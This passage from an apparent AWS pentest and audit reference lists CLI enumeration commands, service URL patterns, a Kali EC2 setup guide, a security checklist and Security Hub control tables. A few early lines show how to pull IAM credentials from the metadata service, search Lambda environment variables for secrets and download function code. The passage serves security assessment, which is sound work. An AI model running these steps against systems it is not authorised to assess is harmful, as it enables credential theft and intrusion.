| EC2 (VM) | List all EC2 (VPC) subnets and their details in the current region | aws ec2 describe-subnets | 
| EC2 (VM) | List all EC2 Elastic Network Interfaces (ENIs) and their details in the current region | aws ec2 describe-network-interfaces | 
| EC2 (VM) | List all EC2 (VPC) security groups and their configuration details in the current region | aws ec2 describe-security-groups | 
| EC2 (VM) | List security groups that allow inbound access from anywhere (0.0.0.0/0) | aws ec2 describe-security-groups --filters Name=ip-permission.cidr,Values='0.0.0.0/0' --query "SecurityGroups[*].[GroupName]" --output text | 
| EC2 (VM) | Retrieve details for the specific security group identified by its Group ID in the specified region | aws ec2 describe-security-groups --group-ids VPC-Security-Group-ID --region region | 
| EC2 (VM) | Instance Metadata Service URL | http://169.254.169.254/latest/meta-data | 
| EC2 (VM) | Additional IAM creds possibly available here | http://169.254.169.254/latest/meta-data/iam/security-credentials/IAM-Role-Name | 
| DirectConnect (VPN) | List DirectConnect (VPN) connections | aws directconnect describe-connections | 
| RDS | List all RDS Snapshots | aws rds describe-db-snapshots --region us-east-1 --snapshot-type manual --query=DBSnapshots[*].DBSnapshotIdentifier | 
| Lambda (Serverless) | List all Lambda functions in the specified region, including their configuration details (up to 50 per call) | aws lambda list-functions --region region | 
| Lambda (Serverless) | Look at environment variables set for secrets and analyze code | aws lambda get-function --function-name lambda-function-name | 
| Lambda (Serverless) | Extract Lambda function's code | aws lambda list-functions --profile uploadcreds \ aws lambda get-function --function-name "LAMBDA-NAME-HERE-FROM-PREVIOUS-QUERY" --query 'Code.Location' --profile uploadcreds \ wget -O lambda-function.zip url-from-previous-query --profile uploadcreds | 
| Kubernetes (EKS) | List EKS clusters | aws eks list-clusters --region region | 
| Kubernetes (EKS) | Update kubeconfig | aws eks update-kubeconfig --name cluster-name --region region | 

────────────────────────────────

#### 1.8. LIST OF AWS URL Services

| Service      | URL                   |
|--------------|-----------------------|
| s3           | `https://{user_provided}.s3.amazonaws.com` |
| cloudfront   | `https://{random_id}.cloudfront.net` |
| ec2          | `https://ec2-{ip-seperated}.compute-1.amazonaws.com` |
| es           | `https://{user_provided}-{random_id}.{region}.es.amazonaws.com` |
| elb          | `http://{user_provided}-{random_id}.{region}.elb.amazonaws.com:80/443` |
| elbv2        | `https://{user_provided}-{random_id}.{region}.elb.amazonaws.com` |
| rds          | `mysql://{user_provided}.{random_id}.{region}.rds.amazonaws.com:3306` |
| rds          | `postgres://{user_provided}.{random_id}.{region}.rds.amazonaws.com:5432` |
| route 53     | `{user_provided}` |
| execute-api  | `https://{random_id}.execute-api.{region}.amazonaws.com/{user_provided}` |
| cloudsearch  | `https://doc-{user_provided}-{random_id}.{region}.cloudsearch.amazonaws.com` |
| transfer     | `sftp://s-{random_id}.server.transfer.{region}.amazonaws.com` |
| iot          | `mqtt://{random_id}.iot.{region}.amazonaws.com:8883` |
| iot          | `https://{random_id}.iot.{region}.amazonaws.com:8443` |
| iot          | `https://{random_id}.iot.{region}.amazonaws.com:443` |
| mq           | `https://b-{random_id}-{1,2}.mq.{region}.amazonaws.com:8162` |
| mq           | `ssl://b-{random_id}-{1,2}.mq.{region}.amazonaws.com:61617` |
| kafka        | `b-{1,2,3,4}.{user_provided}.{random_id}.c{1,2}.kafka.{region}.amazonaws.com` |
| kafka        | `{user_provided}.{random_id}.c{1,2}.kafka.useast-1.amazonaws.com` |
| cloud9       | `https://{random_id}.vfs.cloud9.{region}.amazonaws.com` |
| mediastore   | `https://{random_id}.data.mediastore.{region}.amazonaws.com` |
| kinesisvideo | `https://{random_id}.kinesisvideo.{region}.amazonaws.com` |
| mediaconvert | `https://{random_id}.mediaconvert.{region}.amazonaws.com` |
| mediapackage | `https://{random_id}.mediapackage.{region}.amazonaws.com/in/v1/{random_id}/channel` |

────────────────────────────────

#### 1.9. BASIC TUTORIAL TO CREATE A KALI LINUX EC2 VM ON AWS

- Step 1 - Log in to the AWS Console and go to EC2 → Instances → Launch Instance.
- Step 3 - Name your instance (e.g., Kali-Linux-VM).
- Step 4 - Under Application and OS Images (AMI), click Browse more AMIs, search for “Kali Linux”, and select the official Kali AMI from AWS Marketplace.
- Step 5 - When prompted, accept the subscription (Kali AMIs are free, you only pay for compute).
- Step 6 - Under Instance type, choose the option/config you want. Below are example of the cheapest options:
  - t2.small (Specs: 1 vCPU, 2 GiB RAM, Burstable CPU)
  - t3.micro (Specs: 2 vCPUs, 1 GiB RAM, Better performance than t2.micro)
- Step 7 - Under Key pair, create a new SSH key pair or select an existing one.
- Step 8 - Under Network settings, allow SSH (port 22) from your public IP only (recommended for security).
- Step 9 - Keep storage at the default (usually 8–10 GB gp2), which is the cheapest option.
- Step 10 - Click Launch Instance, wait for it to start, then connect via SSH:
  ```
  ssh -i yourkey.pem ec2-user@<public-ip>
  ```

----------------

### II. AWS SECURITY AUDIT


#### 2.1. AWS SECURITY ASSESSMENT CHECKLIST (GOVERNANCE AND TECHNICAL LEVELS)

A comprehensive checklist for evaluating the security posture of an AWS account across governance, identity, infrastructure, data protection, monitoring, and operations.

  ##### 2.1.1. Governance & Account Management

    ##### AWS Organizations & Account Structure
    [] Multi-account strategy implemented (prod, dev, shared services, security, logging)
    [] Service Control Policies (SCPs) applied to enforce guardrails
    [] Root accounts secured with MFA and no access keys
    [] Contact information updated for all accounts
  
    ##### Policies & Governance
    [] Cloud security policy documented and approved
    [] Shared Responsibility Model understood and applied
    [] CAIQ/CCM governance controls reviewed
    [] Change management process defined for cloud resources
  
  ##### 2.1.2. Identity & Access Management (IAM)

    ##### IAM Users & Roles
    [] IAM users minimized; roles preferred
    [] MFA enforced for all human users
    [] No long-lived access keys unless justified
    [] IAM roles used for applications and services
    
    ##### Permissions & Policies
    [] Least privilege enforced (no `*:*` policies)
    [] Permission boundaries used for delegated admin
    [] IAM Access Analyzer shows no unintended access
    [] Role trust policies restricted (no wildcard principals)
    
    ##### Credential Management
    [] Access keys rotated regularly
    [] Password policy meets security standards
    [] SSO or Identity Center used for workforce access

  ##### 2.1.3. Network & Infrastructure Security

    ##### VPC Architecture
    [] VPCs segmented by environment and sensitivity
    [] Private subnets used for internal workloads
    [] NAT gateways used instead of public IPs
    [] VPC endpoints used for AWS service access
  
    ##### Network Controls
    [] Security Groups follow least privilege
    [] No Security Groups allow `0.0.0.0/0` unless justified
    [] NACLs configured appropriately
    [] Route tables reviewed for unintended exposure
  
    ##### Perimeter Protection
    [] AWS WAF enabled for public applications
    [] AWS Shield Advanced enabled for critical workloads
    [] ALB/NLB listeners use TLS 1.2+

  ##### 2.1.4. Compute & Host Hardening

    ##### EC2 Instances
    [] IMDSv2 enforced
    [] No public EC2 instances unless required
    [] SSM Session Manager used instead of SSH
    [] Patch Manager configured for OS updates
    [] EBS volumes encrypted by default
    
    ##### Containers & Kubernetes
    [] ECR image scanning enabled
    [] EKS clusters use IRSA for pod IAM roles
    [] RBAC configured with least privilege
    [] Network Policies enforced
    [] Fargate used where possible for isolation
    
    ##### Serverless
    [] Lambda functions use least-privilege IAM roles
    [] Environment variables do not contain secrets
    [] Function timeouts and concurrency limits set

  ##### 2.1.5. Data Protection & Storage Security

    ##### S3 Security
    [] Block Public Access enabled at account level
    [] No public buckets unless explicitly required
    [] Bucket policies reviewed for external access
    [] Default encryption enabled (KMS CMKs for sensitive data)
    
    ##### Database & Storage
    [] RDS encryption enabled
    [] RDS backups and retention configured
    [] DynamoDB PITR enabled
    [] EBS encryption enforced
    
    ##### Secrets & Keys
    [] Secrets stored in Secrets Manager or Parameter Store
    [] KMS CMKs used for sensitive workloads
    [] Key rotation enabled where applicable

  ##### 2.1.6. Logging, Monitoring & Threat Detection

    ##### Logging
    [] CloudTrail enabled in all regions
    [] CloudTrail logs centralized in a dedicated account
    [] VPC Flow Logs enabled for all VPCs
    [] S3 access logs enabled for critical buckets
    
    ##### Monitoring
    [] CloudWatch alarms configured for critical events
    [] Application logs centralized
    [] Metric filters for security events (e.g., root login)
    
    ##### Threat Detection
    [] GuardDuty enabled in all regions
    [] Security Hub enabled with AWS Foundational Best Practices
    [] Inspector scanning EC2/ECR/EKS
    [] Access Analyzer enabled

  ##### 2.1.7. Compliance & Continuous Assurance

    ##### AWS Config
    [] AWS Config enabled in all regions
    [] Required rules deployed (CIS, NIST, custom)
    [] Conformance Packs applied where needed
    
    ##### CI/CD Security
    [] IaC scanning (Checkov, tfsec, CFN Guard)
    [] Secrets scanning in pipelines
    [] Artifact signing and image provenance enforced

  ##### 2.1.8. Backup, DR & Incident Response

    ##### Backup & Recovery
    [] AWS Backup configured for all critical workloads
    [] Cross-region backups enabled
    [] Backup immutability enabled (Vault Lock)
    [] Restore tests performed regularly
  
    ##### Incident Response
    [] IR playbooks for AWS documented
    [] Forensics procedures defined (snapshot, log preservation)
    [] GuardDuty findings triage process defined
    [] Access revocation process documented

##### 2.1.9. Security Maturity Scoring (Optional)

  | Domain | Score (1–5) | Notes |
  |--------|-------------|-------|
  | Governance |  |  |
  | IAM |  |  |
  | Network |  |  |
  | Compute |  |  |
  | Data Protection |  |  |
  | Monitoring |  |  |
  | Compliance |  |  |
  | IR & DR |  |  |

────────────────────────────────

#### 2.2. ASSESS THE SECURITY POSTURE OF AN AWS CLOUD ENVIRONMENT USING AWS SECURITY REPORTS

##### 2.2.1 AWS SECURITY HUB

- Use the AWS Security Hub (CSPM) to evaluate resources against the AWS Foundational Security Best Practices (FSBP) and identifies deviations.
  - https://docs.aws.amazon.com/securityhub/latest/userguide/fsbp-standard.html
    
- The AWS Foundational Security Best Practices (FSBP) contain security controls covering several domains:
  - IAM (Identity and Access Management)
  - Logging and monitoring
  - Data protection
  - Network security
  - Compute security
  - Storage security
  - Database security
  - Application security
  - Recovery and resilience

- How to find AWS Foundational Security Best Practices (Security Hub → Security standards → AWS Foundational Security Best Practices)
  - Sign in to the AWS Management Console.
  - In the top search bar, type Security Hub.
  - Select AWS Security Hub.
  - Navigate to Security standards.
  - Find AWS Foundational Security Best Practices v1.0.0.
  - Enable the standard if it is not already enabled.
  - Open the standard to review its security controls and compliance findings.

> Direct access: https://console.aws.amazon.com/securityhub/

- AWS Capability and Required AWS Support plan
  - AWS Security Hub CSPM - No paid support plan required
  - AWS Foundational Security Best Practices (FSBP) = No paid support plan required
  - AWS Config = No paid support plan required
  - Security Hub CSPM findings and compliance dashboard = No paid support plan required
  - Viewing Security Hub CSPM findings inside Trusted Advisor = Business Support+, Enterprise Support or Unified Operations

  
- **AWS Foundational Security Best Practices**
  - **Account, API, infrastructure, logging and compute security**
  
     | Security domain | Control ID | AWS security best practice |
     |---|---|---|
     | Account | Account.1 | Security contact information should be provided for an AWS account |
     | ACM | ACM.1 | Imported and ACM-issued certificates should be renewed after a specified time period |
     | ACM | ACM.2 | RSA certificates managed by ACM should use a key length of at least 2,048 bits |
     | API Gateway | APIGateway.1 | API Gateway REST and WebSocket API execution logging should be enabled |
     | API Gateway | APIGateway.2 | API Gateway REST API stages should be configured to use SSL certificates for backend authentication |
     | API Gateway | APIGateway.3 | API Gateway REST API stages should have AWS X-Ray tracing enabled |
     | API Gateway | APIGateway.4 | API Gateway should be associated with a WAF Web ACL |
     | API Gateway | APIGateway.5 | API Gateway REST API cache data should be encrypted at rest |
     | API Gateway | APIGateway.8 | API Gateway routes should specify an authorization type |
     | API Gateway | APIGateway.9 | Access logging should be configured for API Gateway V2 stages |
     | API Gateway | APIGateway.10 | API Gateway V2 integrations should use HTTPS for private connections |
     | API Gateway | APIGateway.11 | API Gateway domain names should use recommended security policies |
     | AppSync | AppSync.2 | AWS AppSync should have field-level logging enabled |
     | AppSync | AppSync.5 | AWS AppSync GraphQL APIs should not be authenticated with API keys |
     | Athena | Athena.4 | Athena workgroups should have logging enabled |
     | Auto Scaling | AutoScaling.1 | Auto Scaling groups associated with a load balancer should use ELB health checks |
     | Auto Scaling | AutoScaling.2 | Amazon EC2 Auto Scaling groups should cover multiple Availability Zones |
     | Auto Scaling | AutoScaling.3 | Auto Scaling group launch configurations should configure EC2 instances to require IMDSv2 |
     | Auto Scaling | Autoscaling.5 | Amazon EC2 instances launched using Auto Scaling group launch configurations should not have public IP addresses |
     | Auto Scaling | AutoScaling.6 | Auto Scaling groups should use multiple instance types in multiple Availability Zones |
     | Auto Scaling | AutoScaling.9 | Amazon EC2 Auto Scaling groups should use Amazon EC2 launch templates |
     | AWS Backup | Backup.1 | AWS Backup recovery points should be encrypted at rest |
     | Bedrock AgentCore | BedrockAgentCore.1 | Bedrock AgentCore runtimes should be configured with VPC network mode |
     | Bedrock AgentCore | BedrockAgentCore.2 | Bedrock AgentCore Gateways should require authorization for inbound requests |
     | Bedrock AgentCore | BedrockAgentCore.5 | Bedrock AgentCore custom browsers should not use public network mode |
     | Bedrock AgentCore | BedrockAgentCore.6 | Bedrock AgentCore custom browsers should have session recording enabled |
     | Bedrock AgentCore | BedrockAgentCore.7 | Bedrock AgentCore custom code interpreters should use a private network configuration |
     | CloudFormation | CloudFormation.3 | CloudFormation stacks should have termination protection enabled |
     | CloudFormation | CloudFormation.4 | CloudFormation stacks should have associated service roles |
     | CloudFront | CloudFront.1 | CloudFront distributions should have a default root object configured |
     | CloudFront | CloudFront.3 | CloudFront distributions should require encryption in transit |
     | CloudFront | CloudFront.4 | CloudFront distributions should have origin failover configured |
     | CloudFront | CloudFront.5 | CloudFront distributions should have logging enabled |
     | CloudFront | CloudFront.6 | CloudFront distributions should have WAF enabled |
     | CloudFront | CloudFront.7 | CloudFront distributions should use custom SSL/TLS certificates |
     | CloudFront | CloudFront.8 | CloudFront distributions should use SNI to serve HTTPS requests |
     | CloudFront | CloudFront.9 | CloudFront distributions should encrypt traffic to custom origins |
     | CloudFront | CloudFront.10 | CloudFront distributions should not use deprecated SSL protocols between edge locations and custom origins |
     | CloudFront | CloudFront.12 | CloudFront distributions should not point to non-existent S3 origins |
     | CloudFront | CloudFront.13 | CloudFront distributions should use origin access control |
     | CloudFront | CloudFront.15 | CloudFront distributions should use the recommended TLS security policy |
     | CloudFront | CloudFront.16 | CloudFront distributions should use origin access control for Lambda function URL origins |
     | CloudFront | CloudFront.17 | CloudFront distributions should use trusted key groups for signed URLs and cookies |
     | CloudTrail | CloudTrail.1 | CloudTrail should be enabled and configured with at least one multi-Region trail that includes read and write management events |
     | CloudTrail | CloudTrail.2 | CloudTrail should have encryption at rest enabled |
     | CloudTrail | CloudTrail.4 | CloudTrail log file validation should be enabled |
     | CloudTrail | CloudTrail.5 | CloudTrail trails should be integrated with Amazon CloudWatch Logs |
     | CodeBuild | CodeBuild.1 | CodeBuild Bitbucket source repository URLs should not contain sensitive credentials |
     | CodeBuild | CodeBuild.2 | CodeBuild project environment variables should not contain clear text credentials |
     | CodeBuild | CodeBuild.3 | CodeBuild S3 logs should be encrypted |
     | CodeBuild | CodeBuild.4 | CodeBuild project environments should have a logging AWS configuration |
     | CodeBuild | CodeBuild.7 | CodeBuild report group exports should be encrypted at rest |
     | Cognito | Cognito.2 | Cognito identity pools should not allow unauthenticated identities |
     | Cognito | Cognito.3 | Password policies for Cognito user pools should have strong configurations |
     | Cognito | Cognito.4 | Cognito user pools should have threat protection activated with full function enforcement mode for custom authentication |
     | Cognito | Cognito.5 | MFA should be enabled for Cognito user pools |
     | Cognito | Cognito.6 | Cognito user pools should have deletion protection enabled |
     | AWS Config | Config.1 | AWS Config should be enabled and use the service-linked role for resource recording |
     | Amazon Connect | Connect.2 | Connect Customer instances should have CloudWatch logging enabled |
     | Data Firehose | DataFirehose.1 | Firehose delivery streams should be encrypted at rest |
     | DataSync | DataSync.1 | DataSync tasks should have logging enabled |
     | Database Migration Service | DMS.1 | DMS replication instances should not be public |
     | Database Migration Service | DMS.6 | DMS replication instances should have automatic minor version upgrade enabled |
     | Database Migration Service | DMS.7 | DMS replication tasks for the target database should have logging enabled |
     | Database Migration Service | DMS.8 | DMS replication tasks for the source database should have logging enabled |
     | Database Migration Service | DMS.9 | DMS endpoints should use SSL |
     | Database Migration Service | DMS.10 | DMS endpoints for Neptune databases should have IAM authorization enabled |
     | Database Migration Service | DMS.11 | DMS endpoints for MongoDB should have an authentication mechanism enabled |
     | Database Migration Service | DMS.12 | DMS endpoints for Redis OSS should have TLS enabled |
     | Database Migration Service | DMS.13 | DMS replication instances should be configured to use multiple Availability Zones |
     | DocumentDB | DocumentDB.1 | Amazon DocumentDB clusters should be encrypted at rest |
     | DocumentDB | DocumentDB.2 | Amazon DocumentDB clusters should have an adequate backup retention period |
     | DocumentDB | DocumentDB.3 | Amazon DocumentDB manual cluster snapshots should not be public |
     | DocumentDB | DocumentDB.4 | Amazon DocumentDB clusters should publish audit logs to CloudWatch Logs |
     | DocumentDB | DocumentDB.5 | Amazon DocumentDB clusters should have deletion protection enabled |
     | DocumentDB | DocumentDB.6 | Amazon DocumentDB clusters should be encrypted in transit |
     | DynamoDB | DynamoDB.1 | DynamoDB tables should automatically scale capacity with demand |
     | DynamoDB | DynamoDB.2 | DynamoDB tables should have point-in-time recovery enabled |
     | DynamoDB | DynamoDB.3 | DynamoDB Accelerator clusters should be encrypted at rest |
     | DynamoDB | DynamoDB.6 | DynamoDB tables should have deletion protection enabled |
     | DynamoDB | DynamoDB.7 | DynamoDB Accelerator clusters should be encrypted in transit |
  
- **AWS Foundational Security Best Practices**
  - **EC2, network, containers, storage and database security**
    
     | Security domain | Control ID | AWS security best practice |
     |---|---|---|
     | EC2 | EC2.1 | Amazon EBS snapshots should not be configured to be publicly restorable |
     | EC2 | EC2.2 | VPC default security groups should not allow inbound or outbound traffic |
     | EC2 | EC2.3 | Attached Amazon EBS volumes should be encrypted at rest |
     | EC2 | EC2.4 | Stopped EC2 instances should be removed after a specified time period |
     | EC2 | EC2.6 | VPC flow logging should be enabled in all VPCs |
     | EC2 | EC2.7 | EBS default encryption should be enabled |
     | EC2 | EC2.8 | EC2 instances should use Instance Metadata Service Version 2 (IMDSv2) |
     | EC2 | EC2.9 | Amazon EC2 instances should not have a public IPv4 address |
     | EC2 | EC2.10 | Amazon EC2 should be configured to use VPC endpoints that are created for the Amazon EC2 service |
     | EC2 | EC2.15 | Amazon EC2 subnets should not automatically assign public IP addresses |
     | EC2 | EC2.16 | Unused Network Access Control Lists should be removed |
     | EC2 | EC2.17 | Amazon EC2 instances should not use multiple ENIs |
     | EC2 | EC2.18 | Security groups should only allow unrestricted incoming traffic for authorized ports |
     | EC2 | EC2.19 | Security groups should not allow unrestricted access to ports with high risk |
     | EC2 | EC2.20 | Both VPN tunnels for an AWS Site-to-Site VPN connection should be up |
     | EC2 | EC2.21 | Network ACLs should not allow ingress from 0.0.0.0/0 to port 22 or port 3389 |
     | EC2 | EC2.23 | Amazon EC2 Transit Gateways should not automatically accept VPC attachment requests |
     | EC2 | EC2.24 | Amazon EC2 paravirtual instance types should not be used |
     | EC2 | EC2.25 | Amazon EC2 launch templates should not assign public IPs to network interfaces |
     | EC2 | EC2.51 | EC2 Client VPN endpoints should have client connection logging enabled |
     | EC2 | EC2.55 | VPCs should be configured with an interface endpoint for ECR API |
     | EC2 | EC2.56 | VPCs should be configured with an interface endpoint for Docker Registry |
     | EC2 | EC2.57 | VPCs should be configured with an interface endpoint for Systems Manager |
     | EC2 | EC2.58 | VPCs should be configured with an interface endpoint for Systems Manager Incident Manager Contacts |
     | EC2 | EC2.60 | VPCs should be configured with an interface endpoint for Systems Manager Incident Manager |
     | EC2 | EC2.170 | EC2 launch templates should use Instance Metadata Service Version 2 (IMDSv2) |
     | EC2 | EC2.171 | EC2 VPN connections should have logging enabled |
     | EC2 | EC2.172 | EC2 VPC Block Public Access settings should block internet gateway traffic |
     | EC2 | EC2.173 | EC2 Spot Fleet requests with launch parameters should enable encryption for attached EBS volumes |
     | EC2 | EC2.180 | EC2 network interfaces should have source/destination checking enabled |
     | EC2 | EC2.181 | EC2 launch templates should enable encryption for attached EBS volumes |
     | EC2 | EC2.182 | Block public access settings should be enabled for Amazon EBS snapshots |
     | EC2 | EC2.183 | EC2 VPN connections should use IKEv2 protocol |
     | ECR | ECR.1 | ECR private repositories should have image scanning configured |
     | ECR | ECR.2 | ECR private repositories should have tag immutability configured |
     | ECR | ECR.3 | ECR repositories should have at least one lifecycle policy configured |
     | ECS | ECS.2 | ECS services should not have public IP addresses assigned to them automatically |
     | ECS | ECS.3 | ECS task definitions should not share the host's process namespace |
     | ECS | ECS.4 | ECS containers should run as non-privileged |
     | ECS | ECS.5 | ECS task definitions should configure containers to be limited to read-only access to root filesystems |
     | ECS | ECS.8 | Secrets should not be passed as container environment variables |
     | ECS | ECS.9 | ECS task definitions should have a logging configuration |
     | ECS | ECS.10 | ECS Fargate services should run on the latest Fargate platform version |
     | ECS | ECS.12 | ECS clusters should use Container Insights |
     | ECS | ECS.16 | ECS task sets should not automatically assign public IP addresses |
     | ECS | ECS.18 | ECS task definitions should use in-transit encryption for EFS volumes |
     | ECS | ECS.19 | ECS capacity providers should have managed termination protection enabled |
     | ECS | ECS.20 | ECS task definitions should configure non-root users in Linux container definitions |
     | ECS | ECS.21 | ECS task definitions should configure non-administrator users in Windows container definitions |
     | EFS | EFS.1 | Elastic File System should be configured to encrypt file data at rest using AWS KMS |
     | EFS | EFS.2 | Amazon EFS volumes should be in backup plans |
     | EFS | EFS.3 | EFS access points should enforce a root directory |
     | EFS | EFS.4 | EFS access points should enforce a user identity |
     | EFS | EFS.7 | EFS file systems should have automatic backups enabled |
     | EFS | EFS.8 | EFS file systems should be encrypted at rest |
     | EKS | EKS.1 | EKS cluster endpoints should not be publicly accessible |
     | EKS | EKS.2 | EKS clusters should run on a supported Kubernetes version |
     | EKS | EKS.8 | EKS clusters should have audit logging enabled |
     | EKS | EKS.9 | EKS node groups should run on a supported Kubernetes version |
     | ElastiCache | ElastiCache.1 | ElastiCache Redis OSS clusters should have automatic backups enabled |
     | ElastiCache | ElastiCache.2 | ElastiCache clusters should have automatic minor version upgrades enabled |
     | ElastiCache | ElastiCache.3 | ElastiCache replication groups should have automatic failover enabled |
     | ElastiCache | ElastiCache.4 | ElastiCache replication groups should be encrypted at rest |
     | ElastiCache | ElastiCache.5 | ElastiCache replication groups should be encrypted in transit |
     | ElastiCache | ElastiCache.6 | ElastiCache Redis OSS replication groups of earlier versions should have Redis OSS AUTH enabled |
     | ElastiCache | ElastiCache.7 | ElastiCache clusters should not use the default subnet group |
     | Elastic Beanstalk | ElasticBeanstalk.1 | Elastic Beanstalk environments should have enhanced health reporting enabled |
     | Elastic Beanstalk | ElasticBeanstalk.2 | Elastic Beanstalk managed platform updates should be enabled |
     | Elastic Beanstalk | ElasticBeanstalk.3 | Elastic Beanstalk should stream logs to CloudWatch |
     | Elastic Load Balancing | ELB.1 | Application Load Balancer should be configured to redirect all HTTP requests to HTTPS |
     | Elastic Load Balancing | ELB.2 | Classic Load Balancers with SSL/HTTPS listeners should use a certificate provided by AWS Certificate Manager |
     | Elastic Load Balancing | ELB.3 | Classic Load Balancer listeners should be configured with HTTPS or TLS termination |
     | Elastic Load Balancing | ELB.4 | Application Load Balancer should be configured to drop invalid HTTP headers |
     | Elastic Load Balancing | ELB.5 | Application and Classic Load Balancers logging should be enabled |
     | Elastic Load Balancing | ELB.6 | Application, Gateway, and Network Load Balancers should have deletion protection enabled |
     | Elastic Load Balancing | ELB.7 | Classic Load Balancers should have connection draining enabled |
     | Elastic Load Balancing | ELB.8 | Classic Load Balancers with SSL listeners should use a predefined security policy that has strong AWS configuration |
     | Elastic Load Balancing | ELB.9 | Classic Load Balancers should have cross-zone load balancing enabled |
     | Elastic Load Balancing | ELB.10 | Classic Load Balancer should span multiple Availability Zones |
     | Elastic Load Balancing | ELB.12 | Application Load Balancer should be configured with defensive or strictest desync mitigation mode |
     | Elastic Load Balancing | ELB.13 | Application, Network and Gateway Load Balancers should span multiple Availability Zones |
     | Elastic Load Balancing | ELB.14 | Classic Load Balancer should be configured with defensive or strictest desync mitigation mode |
     | Elastic Load Balancing | ELB.17 | Application and Network Load Balancers with listeners should use recommended security policies |
     | Elastic Load Balancing | ELB.18 | Application and Network Load Balancer listeners should use secure protocols to encrypt data in transit |
     | Elastic Load Balancing | ELB.21 | Application and Network Load Balancer target groups should use encrypted health check protocols |
     | Elastic Load Balancing | ELB.22 | ELB target groups should use encrypted transport protocols |
     | EMR | EMR.1 | Amazon EMR cluster primary nodes should not have public IP addresses |
     | EMR | EMR.2 | Amazon EMR block public access setting should be enabled |
     | EMR | EMR.3 | Amazon EMR security configurations should be encrypted at rest |
     | EMR | EMR.4 | Amazon EMR security configurations should be encrypted in transit |
     | Elasticsearch | ES.1 | Elasticsearch domains should have encryption at rest enabled |
     | Elasticsearch | ES.2 | Elasticsearch domains should not be publicly accessible |
     | Elasticsearch | ES.3 | Elasticsearch domains should encrypt data sent between nodes |
     | Elasticsearch | ES.4 | Elasticsearch domain error logging to CloudWatch Logs should be enabled |
     | Elasticsearch | ES.5 | Elasticsearch domains should have audit logging enabled |
     | Elasticsearch | ES.6 | Elasticsearch domains should have at least three data nodes |
     | Elasticsearch | ES.7 | Elasticsearch domains should be configured with at least three dedicated master nodes |
     | Elasticsearch | ES.8 | Connections to Elasticsearch domains should be encrypted using the latest TLS security policy |
     | EventBridge | EventBridge.3 | EventBridge custom event buses should have a resource-based policy attached |
     | FSx | FSx.1 | FSx for OpenZFS file systems should be configured to copy tags to backups and volumes |
     | FSx | FSx.2 | FSx for Lustre file systems should be configured to copy tags to backups |
     | FSx | FSx.3 | FSx for OpenZFS file systems should be configured for Multi-AZ deployment |
     | FSx | FSx.4 | FSx for NetApp ONTAP file systems should be configured for Multi-AZ deployment |
     | FSx | FSx.5 | FSx for Windows File Server file systems should be configured for Multi-AZ deployment |
     | Glue | Glue.3 | AWS Glue machine learning transforms should be encrypted at rest |
     | Glue | Glue.4 | AWS Glue Spark jobs should run on supported versions of AWS Glue |
  
- **AWS Foundational Security Best Practices**
  - **Identity, threat detection, encryption, databases, data protection and application security**
  
     | Security domain | Trusted Security Control ID | What it checks / security objective |
     |---|---|---|
     | GuardDuty | GuardDuty.1 | GuardDuty should be enabled |
     | GuardDuty | GuardDuty.5 | GuardDuty EKS Audit Log Monitoring should be enabled |
     | GuardDuty | GuardDuty.6 | GuardDuty Lambda Protection should be enabled |
     | GuardDuty | GuardDuty.7 | GuardDuty EKS Runtime Monitoring should be enabled |
     | GuardDuty | GuardDuty.8 | GuardDuty Malware Protection for EC2 should be enabled |
     | GuardDuty | GuardDuty.9 | GuardDuty RDS Protection should be enabled |
     | GuardDuty | GuardDuty.10 | GuardDuty S3 Protection should be enabled |
     | GuardDuty | GuardDuty.11 | GuardDuty Runtime Monitoring should be enabled |
     | GuardDuty | GuardDuty.12 | GuardDuty ECS Runtime Monitoring should be enabled |
     | GuardDuty | GuardDuty.13 | GuardDuty EC2 Runtime Monitoring should be enabled |
     | IAM | IAM.1 | IAM policies should not allow full administrative privileges using wildcard permissions |
     | IAM | IAM.2 | IAM users should not have IAM policies attached directly |
     | IAM | IAM.3 | IAM users' access keys should be rotated every 90 days or less |
     | IAM | IAM.4 | Root user access keys should not exist |
     | IAM | IAM.5 | MFA should be enabled for IAM users with console passwords |
     | IAM | IAM.6 | Hardware MFA should be enabled for the root user |
     | IAM | IAM.7 | IAM password policies should enforce strong passwords |
     | IAM | IAM.8 | Unused IAM user credentials should be removed |
     | IAM | IAM.21 | IAM customer managed policies should not allow wildcard actions for services |
     | Inspector | Inspector.1 | Amazon Inspector EC2 scanning should be enabled |
     | Inspector | Inspector.2 | Amazon Inspector ECR scanning should be enabled |
     | Inspector | Inspector.3 | Amazon Inspector Lambda code scanning should be enabled |
     | Inspector | Inspector.4 | Amazon Inspector Lambda standard scanning should be enabled |
     | Kinesis | Kinesis.1 | Kinesis streams should be encrypted at rest |
     | Kinesis | Kinesis.3 | Kinesis streams should have an adequate data retention period |
     | KMS | KMS.1 | IAM customer managed policies should not allow decryption actions on all KMS keys |
     | KMS | KMS.2 | IAM principals should not have inline policies allowing decryption actions on all KMS keys |
     | KMS | KMS.3 | AWS KMS keys should not be deleted unintentionally |
     | KMS | KMS.5 | KMS keys should not be publicly accessible |
     | Lambda | Lambda.1 | Lambda function policies should prohibit public access |
     | Lambda | Lambda.2 | Lambda functions should use supported runtimes |
     | Lambda | Lambda.5 | VPC Lambda functions should operate in multiple Availability Zones |
     | Macie | Macie.1 | Amazon Macie should be enabled |
     | Macie | Macie.2 | Macie automated sensitive data discovery should be enabled |
     | Amazon MQ | MQ.2 | ActiveMQ brokers should stream audit logs to CloudWatch |
     | Amazon MSK | MSK.1 | MSK clusters should encrypt traffic between broker nodes |
     | Amazon MSK | MSK.3 | MSK Connect connectors should encrypt data in transit |
     | Amazon MSK | MSK.4 | MSK clusters should have public access disabled |
     | Amazon MSK | MSK.5 | MSK connectors should have logging enabled |
     | Amazon MSK | MSK.6 | MSK clusters should disable unauthenticated access |
     | Neptune | Neptune.1 | Neptune DB clusters should be encrypted at rest |
     | Neptune | Neptune.2 | Neptune DB clusters should publish audit logs to CloudWatch Logs |
     | Neptune | Neptune.3 | Neptune DB cluster snapshots should not be public |
     | Neptune | Neptune.4 | Neptune DB clusters should have deletion protection enabled |
     | Neptune | Neptune.5 | Neptune DB clusters should have automated backups enabled |
     | Neptune | Neptune.6 | Neptune DB cluster snapshots should be encrypted at rest |
     | Neptune | Neptune.7 | Neptune DB clusters should have IAM database authentication enabled |
     | Neptune | Neptune.8 | Neptune DB clusters should be configured to copy tags to snapshots |
     | Network Firewall | NetworkFirewall.2 | Network Firewall logging should be enabled |
     | Network Firewall | NetworkFirewall.3 | Network Firewall policies should have at least one rule group associated |
     | Network Firewall | NetworkFirewall.4 | The default stateless action should be drop or forward for full packets |
     | Network Firewall | NetworkFirewall.5 | The default stateless action should be drop or forward for fragmented packets |
